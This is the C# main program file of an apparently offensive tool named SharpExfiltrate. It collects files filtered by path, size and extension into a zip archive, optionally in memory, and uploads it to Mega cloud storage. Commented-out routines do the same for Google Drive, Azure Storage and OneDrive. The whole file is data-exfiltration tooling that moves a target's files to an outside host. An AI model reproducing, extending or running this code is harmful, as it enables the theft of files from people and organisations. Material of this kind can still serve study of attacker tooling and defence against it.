using CommandLine;
using SharpExfiltrate.Models;
using SharpExfiltrate.Modules;
using System;
using System.Threading.Tasks;

namespace SharpExfiltrate
{
    public class Program
    {
        public static void ShowBanner()
        {
            Console.WriteLine(@"                    
                        _ooOoo_
                       o8888888o
                       88"" . ""88
                       (| -_- |)
                       O\  =  /O
                    ____/`---'\____
                  .'  \\|     |//  `.
                 /  \\|||  :  |||//  \
                /  _||||| -:- |||||_  \
                |   | \\\  -  /'| |   |
                | \_|  `\`---'//  |_/ |
                \  .-\__ `-. -'__/-.  /
              ___`. .'  /--.--\  `. .'___
           ."""" '<  `.___\_<|>_/___.' _> \"""".
          | | :  `- \`. ;`. _/; .'/ /  .' ; |
          \  \ `-.   \_\_`. _.'_/_/  -' _.' /
===========`-.`___`-.__\ \___  /__.-'_.'_.-'================
                        `=--=-'");

        }
        /*
        public static async Task<int> RunGoogleDrive(GoogleDriveOptions googleDriveOptions)
        {
            var fileHandlingModule = new FileHandling(googleDriveOptions.FilePath, googleDriveOptions.FileSize, googleDriveOptions.FileExtensions, googleDriveOptions.MemoryOnly);

            var oneDriveModule = new GoogleDrive(googleDriveOptions);

            var zipFileData = fileHandlingModule.PrepareZipFile();

            if (zipFileData.entryCount == 0)
            {
                Console.WriteLine("[+] No files compressed, check size and extension filter!");
                return 0;
            }

            await oneDriveModule.UploadFile(zipFileData.zipStream, zipFileData.newFileName);

            return 0;

        }


        public static async Task<int> RunAzureStorage(AzureStorageOptions azureStorageOptions)
        {
            var fileHandlingModule = new FileHandling(azureStorageOptions.FilePath, azureStorageOptions.FileSize, azureStorageOptions.FileExtensions, azureStorageOptions.MemoryOnly);

            var azureStorageModule = new AzureStorage(azureStorageOptions.ConnectionString);

            var zipFileData = fileHandlingModule.PrepareZipFile();

            if (zipFileData.entryCount == 0)
            {
                Console.WriteLine("[+] No files compressed, check your size and extension filter!");
                return 0;
            }

            await azureStorageModule.UploadFile(zipFileData.zipStream, zipFileData.newFileName);

            return 0;

        }

        public static async Task<int> RunOneDrive(OneDriveOptions oneDriveOptions)
        {

            var fileHandlingModule = new FileHandling(oneDriveOptions.FilePath, oneDriveOptions.FileSize, oneDriveOptions.FileExtensions, oneDriveOptions.MemoryOnly);

            var oneDriveModule = new OneDrive(oneDriveOptions);

            var zipFileData = fileHandlingModule.PrepareZipFile();

            if (zipFileData.entryCount == 0) {
                Console.WriteLine("[+] No files compressed, check your size and extension filter!");
                return 0;
            }

            await oneDriveModule.UploadFile(zipFileData.zipStream, zipFileData.newFileName);

            return 0;
        }
        */
        public static async Task<int> RunMega(MegaOptions megaOptions)
        {
            var fileHandlingModule = new FileHandling(megaOptions.FilePath, megaOptions.FileSize, megaOptions.FileExtensions, megaOptions.MemoryOnly);
            var megaModule = new Mega(megaOptions);
            var zipFileData = fileHandlingModule.PrepareZipFile();
            if (zipFileData.entryCount == 0)
            {
                Console.WriteLine("[+] No files compressed, check your size and extension filter!");
                return 0;
            }
            await megaModule.UploadFile(zipFileData.zipStream, zipFileData.newFileName);
            return 0;
        }
        public static void Main(string[] args)
        {

            ShowBanner();
            CommandLine.Parser.Default.ParseArguments< MegaOptions>(args).MapResult(
               // (OneDriveOptions opts) => RunOneDrive(opts).GetAwaiter().GetResult(),
               // (GoogleDriveOptions opts) => RunGoogleDrive(opts).GetAwaiter().GetResult(),
               // (AzureStorageOptions opts) => RunAzureStorage(opts).GetAwaiter().GetResult(),
                (MegaOptions opts) => RunMega(opts).GetAwaiter().GetResult(), errs => 1);
        }
    }
}
